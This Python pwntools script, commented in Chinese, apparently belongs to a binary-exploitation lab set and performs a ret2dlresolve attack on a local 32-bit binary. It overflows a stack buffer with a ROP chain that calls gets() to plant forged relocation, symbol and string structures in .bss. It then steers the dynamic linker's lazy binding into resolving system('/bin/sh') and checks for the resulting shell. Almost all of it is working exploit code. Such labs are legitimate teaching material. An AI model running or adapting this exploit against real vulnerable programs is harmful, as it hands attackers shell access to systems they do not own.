#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
OPT-01 ret2dlresolve 利用脚本（pwntools Ret2dlresolvePayload 实现）
====================================================================
不泄露任何地址、不依赖 libc 文件，伪造动态链接延迟绑定所需数据结构，
诱使 _dl_runtime_resolve 解析出 system 并执行 "/bin/sh"。

两阶段：
  阶段 A（栈 ROP）：gets(伪造数据区地址) 先把伪造结构读入 bss 高地址，
                    随后以伪造的 reloc 下标进入 PLT[0] 解析流程；
  阶段 B（数据投递）：发送 Ret2dlresolvePayload 构造好的
                    Elf32_Rel / Elf32_Sym / "system" / "/bin/sh" 原始字节。

报告中同时给出手工推导：.rel.plt、.dynsym、.dynstr 的表项布局与 r_info 编码。
"""
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent.parent / "common"))
import pwnkit                                        # noqa: E402
from pwn import ROP, Ret2dlresolvePayload, log      # noqa: E402

BINARY = str(Path(__file__).resolve().parent / "ret2dlresolve")


def main() -> int:
    elf = pwnkit.setup(BINARY)
    pwnkit.assert_offset(BINARY, pwnkit.CANONICAL_OFFSET)

    # 伪造结构落点：bss 高位预留区，避开现有 GOT/数据，且地址字节不含 0x0a
    data_addr = elf.bss() + 0x200
    assert (data_addr & 0xFF) != 0x0A, "数据区地址含 \\n 字节，gets 会截断"
    dl = Ret2dlresolvePayload(elf, symbol="system",
                              args=["/bin/sh"], data_addr=data_addr)

    rop = ROP(elf)
    # 阶段 A-1：gets(dl.data_addr)，把伪造的重定位/符号/字符串读入数据区
    rop.gets(dl.data_addr)
    # 阶段 A-2：以伪造下标进入动态链接器解析 system，并令其参数指向 "/bin/sh"
    rop.ret2dlresolve(dl)
    log.info(f"伪造数据区 data_addr = {data_addr:#x}")
    log.info(f"PLT[0] 解析入口 = {elf.get_section_by_name('.plt').header.sh_addr:#x}")
    log.info("ROP 链:\n" + rop.dump())

    payload1 = b"A" * pwnkit.CANONICAL_OFFSET + rop.chain()

    io = pwnkit.start(BINARY)
    io.recvline()                       # banner
    io.sendline(payload1)               # 触发 gets(数据区) 后进入解析流程
    io.sendline(dl.payload)             # 阶段 B：投递伪造结构（gets 可传输 \\x00）

    ok, data = pwnkit.check_shell(io)
    print(data.decode("utf-8", "replace"))
    pwnkit.save_evidence(__file__, f"run_{pwnkit.stamp()}.log",
                         data.decode("utf-8", "replace"))

    if ok:
        log.success("ret2dlresolve 无泄露劫持延迟绑定成功拿到 shell")
        return 0
    log.failure("ret2dlresolve 利用失败")
    return 1


if __name__ == "__main__":
    sys.exit(main())
